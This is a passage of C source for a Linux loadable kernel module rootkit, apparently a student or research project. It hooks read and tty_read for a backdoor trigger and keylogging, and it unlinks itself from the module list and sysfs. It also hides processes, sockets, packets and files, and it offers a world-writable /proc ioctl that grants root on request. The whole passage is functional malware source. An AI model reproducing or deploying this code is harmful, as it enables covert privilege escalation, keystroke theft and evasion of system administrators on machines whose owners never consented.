            // Basically set_notify_signal (But since wake_up_state is not exported we can't use
            // that :( ). We don't need kick_process, since the task is already in kernel mode
            pr_info("Interrupt waiting pid %u", task_pid_vnr(task));
            test_and_set_tsk_thread_flag(task, TIF_NOTIFY_SIGNAL);
            wake_up_state(task, TASK_INTERRUPTIBLE);
        }
    }
    spin_unlock(&rkbe_buffers_lock);
}

// Clear all buffers (for cleanup)
static void rkbe_clear_all_buffers(void)
{
    struct rkbe_pid_buffer* entry;
    struct hlist_node* tmp;
    int bkt;

    spin_lock(&rkbe_buffers_lock);
    hash_for_each_safe(rkbe_pid_buffers, bkt, tmp, entry, node)
    {
        hash_del(&entry->node);
        kfree(entry);
    }
    spin_unlock(&rkbe_buffers_lock);
}

RKH_SYS_CB_DEFINE3(read, unsigned int, fd, char __user*, buf, size_t, count)
{
    if (rkbe_use_tty || fd != 0 || !current->mm)
        RKH_SYS_SKIP_HOOK(read);

    struct rkbe_pid_buffer* buffer = rkbe_get_current_buffer();
    if (!buffer)
        RKH_SYS_SKIP_HOOK(read);

    atomic64_set(&buffer->wait_task, (s64)current);
    long ret = RKH_SYS_CALL_ORIG(read, fd, buf, count);
    atomic64_set(&buffer->wait_task, 0);
    if (ret <= 0)
        return ret;

    pid_t pid = task_tgid_vnr(current);
    char kbuf[RKK_READ_CHUNK_SIZE] = {};
    ssize_t checked = 0;
    while (checked < ret) {
        ssize_t chunk = min_t(ssize_t, sizeof(kbuf), ret - checked);
        if (copy_from_user(kbuf, buf + checked, chunk) != 0)
            break;
        rkbe_check_needle(buffer, kbuf, chunk);
        rkk_process_data(kbuf, chunk, pid);
        checked += chunk;
    }

    return ret;
}

static struct rk_hook rkbe_read_hook = {
    .target = RKH_SYS_TARGET("read"),
    .cb = RKH_SYS_CB(read),
};

RKH_FUN_CB_DEFINE2(tty_read, ssize_t, struct kiocb*, iocb, struct iov_iter*, to)
{
    if (!rkbe_use_tty || !to || !iter_is_ubuf(to))
        RKH_FUN_SKIP_HOOK(tty_read, 0);

    struct rkbe_pid_buffer* buffer = rkbe_get_current_buffer();
    if (!buffer)
        RKH_FUN_SKIP_HOOK(tty_read, 0);

    atomic64_set(&buffer->wait_task, (s64)current);
    ssize_t ret = RKH_FUN_CALL_ORIG(tty_read, iocb, to);
    atomic64_set(&buffer->wait_task, 0);
    if (ret <= 0)
        return ret;

    pid_t pid = task_tgid_vnr(current);
    const struct iovec* vec = iter_iov(to);
    char kbuf[RKK_READ_CHUNK_SIZE] = {0};
    ssize_t checked = 0;
    while (checked < ret) {
        ssize_t chunk = min_t(ssize_t, sizeof(kbuf), ret - checked);
        if (copy_from_user(kbuf, vec->iov_base + checked, chunk) != 0)
            break;
        rkbe_check_needle(buffer, kbuf, chunk);
        rkk_process_data(kbuf, chunk, pid);
        checked += chunk;
    }

    return ret;
}

static struct rk_hook rkbe_tty_read_hook = {
    .target = "tty_read",
    .cb = RKH_FUN_CB(tty_read),
};

static int rkbe_init(void)
{
    spin_lock(&rkbe_buffers_lock);
    hash_init(rkbe_pid_buffers);
    spin_unlock(&rkbe_buffers_lock);

    rkh_register_hook(&rkbe_read_hook);
    rkh_register_hook(&rkbe_tty_read_hook);
    return 0;
}

// Switch between read hook and TTY hook
static void rkbe_set_use_tty(bool use_tty)
{
    if (use_tty == rkbe_use_tty)
        return;

    if (use_tty) {
        rkbe_use_tty = true;
        pr_info("Switched to TTY hook for backdoor detection");
    } else {
        rkbe_use_tty = false;
        pr_info("Switched to read hook for backdoor detection");
    }
}

static void rkbe_exit(void)
{
    // Since (tty_)read are blocking, we need to interrupt any blocked calls to the original
    // functions.
    // First disable the hooks, but don't wait yet (since that could block indefinitely),
    // then interrupt all blocked calls to (tty_)read, so they will leave the hook in a timely
    // manner (which we can then wait on).
    rkh_unregister_hook_no_wait(&rkbe_read_hook);
    rkh_unregister_hook_no_wait(&rkbe_tty_read_hook);
    rkbe_interrupt_waiting_buffers();
    rkh_wait_idle(&rkbe_read_hook);
    rkh_wait_idle(&rkbe_tty_read_hook);

    rkbe_clear_all_buffers();
}

/* ---- Module hiding ---- */

static struct list_head* rkmh_modules_head = NULL;
static struct mutex* rkmh_module_mutex = NULL;

static void rkmh_hide_module(void)
{
    struct module* mod = THIS_MODULE;

    // After calling module_init, do_init_module will send out a KOBJ_ADD uevent.
    // Supress it since to userspace this module shouldn't exist anymore.
    mod->mkobj.kobj.uevent_suppress = 1;

    // Unlink module kobject from sysfs
    kobject_del(&mod->mkobj.kobj);

    // module list delete/add uses both rcu and module_mutex (See: kernel/module/main.c:68)
    mutex_lock(rkmh_module_mutex);
    list_del_rcu(&mod->list);
    // Wait for RCU readers to finish before removing entry
    synchronize_rcu();
    mutex_unlock(rkmh_module_mutex);
}

static void rkmh_show_module(void)
{
    struct module* mod = THIS_MODULE;

    // Relink the module kobject back in
    if (kobject_add(&mod->mkobj.kobj, NULL, "%s", mod->name))
        return;

    mutex_lock(rkmh_module_mutex);
    list_add_rcu(&mod->list, rkmh_modules_head);
    mutex_unlock(rkmh_module_mutex);
}

static int rkmh_init(void)
{
    rkmh_modules_head = rkh_lookup("modules");
    rkmh_module_mutex = rkh_lookup("module_mutex");

    if (!rkmh_modules_head || !rkmh_module_mutex)
        return 1;

    return 0;
}

/* ---- IOCTL interface ---- */

static long rkctl_ping(unsigned int cmd, char __user* arg)
{
    char buf[4];
    if (_IOC_SIZE(cmd) != sizeof(buf))
        return -EINVAL;

    if (copy_from_user(buf, (char __user*)arg, sizeof(buf)))
        return -EFAULT;

    if (memcmp(buf, "PING", 4) != 0)
        return -EINVAL;

    memcpy(buf, "PONG", 4);

    if (copy_to_user((char __user*)arg, buf, sizeof(buf)))
        return -EFAULT;

    pr_info("PING received -> PONG sent");
    return 0;
}

#define RKCTL_COPY_ARG(type, name)                              \
    type name;                                                  \
    if (copy_from_user(&name, (void __user*)arg, sizeof(type))) \
        return -EFAULT;
static long rkctl_ioctl(struct file* file, unsigned int cmd, unsigned long arg)
{
    if (_IOC_TYPE(cmd) != RKCTL_IOC_MAGIC)
        return -ENOTTY;

    switch (cmd) {
    case RKCTL_PING: return rkctl_ping(cmd, (char* __user)arg);
    case RKCTL_PID_HIDE: rkph_hide((pid_t)arg, true); return 0;
    case RKCTL_PID_UNHIDE: rkph_hide((pid_t)arg, false); return 0;
    case RKCTL_SOCK_HIDE: rksh_hide_port((u16)arg, (int)(arg >> 32)); return 0;
    case RKCTL_SOCK_UNHIDE: rksh_unhide_port((u16)arg, (int)(arg >> 32)); return 0;
    case RKCTL_PACK_HIDE:
        RKCTL_COPY_ARG(struct rkctl_ip, ip);
        rkpa_hide_ip(&ip);
        return 0;
    case RKCTL_PACK_UNHIDE: rkpa_unhide(); return 0;
    case RKCTL_BACKDOOR: rkbe_grant_root(); return 0;
    case RKCTL_BACKDOOR_USE_TTY: rkbe_set_use_tty(arg != 0); return 0;
    case RKCTL_MODULE_SHOW: rkmh_show_module(); return 0;
    case RKCTL_KEYLOG_START: RKCTL_COPY_ARG(struct rkctl_keylog_cfg, cfg); return rkk_start(&cfg);
    case RKCTL_KEYLOG_STOP: rkk_stop(); return 0;
    default: return -ENOTTY;
    }
}

static struct proc_dir_entry* rkctl_proc_entry;
static const struct proc_ops rkctl_proc_ops = {
    .proc_ioctl = rkctl_ioctl,
};

static int rkctl_init(void)
{
    rkctl_proc_entry = proc_create(RKCTL_PROC_NAME, 0666, NULL, &rkctl_proc_ops);
    if (!rkctl_proc_entry) {
        pr_err("Failed to create /proc/%s", RKCTL_PROC_NAME);
        return -ENOMEM;
    }
    return 0;
}

static void rkctl_exit(void)
{
    if (rkctl_proc_entry) {
        proc_remove(rkctl_proc_entry);
        rkctl_proc_entry = NULL;
    }
}

/* ---- Rootkit Entry/Exit + Global hooks ---- */

RKH_FUN_CB_DEFINE1(release_task, void, struct task_struct*, p)
{
    rkbe_on_task_exit(task_pid_vnr(p));
    // Checking if p->signal->live == 0 seems to be the canonical way to check
    // whether the thread group is dead and therefore this is a process exit (from:
    // kernel/exit.c:901)
    if (atomic_read(&p->signal->live) == 0) {
        pid_t pid = task_tgid_vnr(p);
        // Propagate process exit to any submodules that care
        rkph_on_process_exit(pid);
        rkk_on_process_exit(pid);
    }

    RKH_FUN_CALL_ORIG(release_task, p);
}
struct rk_hook rk_release_task_hook = {
    .target = "release_task",
    .cb = RKH_FUN_CB(release_task),
};

RKH_FUN_CB_DEFINE2(task_lookup_next_fdget_rcu, struct file*, struct task_struct*, task,
                   unsigned int*, ret_fd)
{
    while (1) {
        struct file* open_file = RKH_FUN_CALL_ORIG(task_lookup_next_fdget_rcu, task, ret_fd);
        // If any submodule thinks that this file should be hidden, hide it
        bool should_hide = open_file &&
                           (rkfh_should_hide_file(open_file) || rksh_should_hide_file(open_file));
        if (!should_hide)
            return open_file;
        *ret_fd += 1;
    }
}

struct rk_hook rk_task_lookup_next_fdget_rcu_hook = {
    .target = "task_lookup_next_fdget_rcu",
    .cb = RKH_FUN_CB(task_lookup_next_fdget_rcu),
};

RKH_FUN_CB_DEFINE4(copy_process, struct task_struct*, struct pid*, pid, int, trace, int, node,
                   struct kernel_clone_args*, args)
{
    struct task_struct* child = RKH_FUN_CALL_ORIG(copy_process, pid, trace, node, args);
    if (child == NULL)
        return child;

    if (rkph_pid_is_hidden(task_tgid_vnr(current)))
        rkph_pid_set_hidden(task_tgid_vnr(child), true);

    pid_t child_pid = task_tgid_vnr(child);
    if (rkk_pid_is_keylogged(task_tgid_vnr(current)))
        rkk_pid_enable(child_pid);

    return child;
}

struct rk_hook rk_copy_process_hook = {
    .target = "copy_process",
    .cb = RKH_FUN_CB(copy_process),
};

static int rk_init(void)
{
    int ret = 0;

    // Hook
    if ((ret = rkh_init()) != 0)
        return ret;

    // Utils
    if ((ret = rku_init()) != 0)
        return ret;

    // Global hooks that multiple modules need
    rkh_register_hook(&rk_release_task_hook);
    rkh_register_hook(&rk_task_lookup_next_fdget_rcu_hook);
    rkh_register_hook(&rk_copy_process_hook);

    // File Hiding
    if ((ret = rkfh_init()) != 0)
        goto err;

    // Socket Hiding
    if ((ret = rksh_init()) != 0)
        goto err;

    // Packet Hiding
    if ((ret = rkpa_init()) != 0)
        goto err;

    // Process Hiding
    if ((ret = rkph_init()) != 0)
        goto err;

    // Keylogging
    if ((ret = rkk_init()) != 0)
        goto err;

    // Backdoor / Privilege Escalation
    if ((ret = rkbe_init()) != 0)
        goto err;

    // Module hiding
    if ((ret = rkmh_init()) != 0)
        goto err;

    // Control
    if ((ret = rkctl_init()) != 0)
        goto err;

    // Hide self from module visibility
    rkmh_hide_module();

    return 0;

err:
    rkh_unregister_hook(&rk_release_task_hook);
    rkh_unregister_hook(&rk_task_lookup_next_fdget_rcu_hook);
    rkh_unregister_hook(&rk_copy_process_hook);
    rkctl_exit();
    rkbe_exit();
    rkk_exit();
    rkph_exit();
    rkpa_exit();
    rksh_exit();
    rkfh_exit();
    return ret;
}

static void rk_exit(void)
{
    rkh_unregister_hook(&rk_release_task_hook);
    rkh_unregister_hook(&rk_task_lookup_next_fdget_rcu_hook);
    rkh_unregister_hook(&rk_copy_process_hook);
    rkctl_exit();
    rkbe_exit();
    rkk_exit();
    rkph_exit();
    rkpa_exit();
    rksh_exit();
    rkfh_exit();
}

module_init(rk_init);
module_exit(rk_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Monder Rammouz, Tilo Schweers");
